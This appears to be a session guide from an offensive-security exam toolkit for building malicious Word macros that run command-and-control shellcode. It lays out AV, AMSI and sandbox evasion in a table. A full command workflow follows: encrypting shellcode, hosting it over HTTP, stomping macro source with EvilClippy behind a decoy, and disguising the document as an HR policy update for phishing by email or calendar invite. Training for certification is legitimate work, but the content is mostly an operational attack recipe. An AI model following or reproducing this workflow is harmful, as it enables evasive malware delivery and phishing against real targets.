# Session 4: VBA Macros with Bypass — Complete Guide

## What We Built

| File | Encryption | Execution Method | Best For |
|------|-----------|-----------------|----------|
| `vba_runner_basic.vba` | XOR | Direct VirtualAlloc in VBA | Quick testing |
| `vba_runner_wmi_dechain.vba` | AES (via cradle) | WMI → PowerShell → Cradle | **EXAM PRIMARY** ⭐ |
| `vba_runner_aes.vba` | AES (self-contained) | .NET COM or PS bridge | Air-gapped targets |
| `vba_stomping_guide.md` | N/A | EvilClippy source removal | Anti-AV layer |

---

## Decision Tree: Which Macro to Use

```
Can target reach your HTTP server?
├── YES → vba_runner_wmi_dechain.vba ⭐
│         (WMI dechains process, cradle handles AES + AMSI)
│
└── NO → vba_runner_aes.vba
          (self-contained AES, no download needed)

Then ALWAYS apply:
  └── VBA stomping with EvilClippy (replace source code)
```

---

## Theory: Why Macros Get Caught

| Detection Layer | What It Catches | Our Evasion |
|----------------|----------------|-------------|
| Static AV scan | VBA source code patterns (VirtualAlloc, Shell, etc.) | VBA stomping removes source |
| Behavioral: parent-child | WINWORD.EXE → powershell.exe | WMI dechaining |
| AMSI scanning | PowerShell script content | AMSI bypass in cradle |
| Shellcode signatures | Known beacon patterns | AES-256 encryption |
| Sandbox analysis | Runs macro in isolated VM | Sleep + doc name + CPU checks |

---

## Complete Exam Workflow

```bash
# ═══════════════════════════════════════════
# KALI: Prepare payloads
# ═══════════════════════════════════════════

# 1. Generate shellcode from Adaptix C2
#    Agents → Generate → Format: Shellcode → Save as agent.bin

# 2. Encrypt for HTTP delivery (used by WMI dechain macro)
cd ~/osep_toolkit/shellcode_runners
python3 aes_encoder.py agent.bin -p "ExamP@ss!" -s

# 3. Prepare HTTP delivery files
cd ~/osep_toolkit/powershell_runners
python3 prepare_delivery.py ../shellcode_runners/agent.bin.aes

# 4. Copy cradle to delivery directory
cp ps_runner_cradle.ps1 delivery/

# 5. Start HTTP server
cd delivery && python3 -m http.server 80

# ═══════════════════════════════════════════
# WINDOWS: Create the document
# ═══════════════════════════════════════════

# 6. Open Word → Alt+F11
# 7. Paste vba_runner_wmi_dechain.vba into ThisDocument
#    (change LHOST to your Kali IP first!)
# 8. Save as payload.doc (Word 97-2003 format)
# 9. Close Word

# ═══════════════════════════════════════════
# KALI: Stomp the macro
# ═══════════════════════════════════════════

# 10. Create benign decoy
cat > benign.vba << 'EOF'
Sub AutoOpen()
    MsgBox "Document updated."
End Sub
Sub Document_Open()
    MsgBox "Document updated."
End Sub
EOF

# 11. Stomp + hide
mono ~/tools/EvilClippy/EvilClippy.exe -s benign.vba -g payload.doc

# 12. Rename and deliver
mv payload_EvilClippy.doc HR_Policy_Update.doc

# ═══════════════════════════════════════════
# DELIVERY: Send to target
# ═══════════════════════════════════════════
# - Email attachment
# - Upload to file share
# - Calendar phishing with attachment (from study notes)
```

---

## Toolkit Structure After Session 4

```
osep_toolkit/
├── adaptix_c2/                    ← Session 1
├── amsi_bypasses/                 ← Pre-built
├── shellcode_runners/             ← Session 2
├── powershell_runners/            ← Session 3
├── vba_macros/                    ← NEW (Session 4)
│   ├── vba_runner_basic.vba       ← XOR, direct exec (testing)
│   ├── vba_runner_wmi_dechain.vba ← WMI dechain + AES cradle ⭐
│   ├── vba_runner_aes.vba         ← Self-contained AES (air-gapped)
│   ├── vba_stomping_guide.md      ← EvilClippy instructions
│   └── SESSION4_GUIDE.md          ← This file
└── MASTER_PROMPT_FOR_NEW_CHAT.md
```
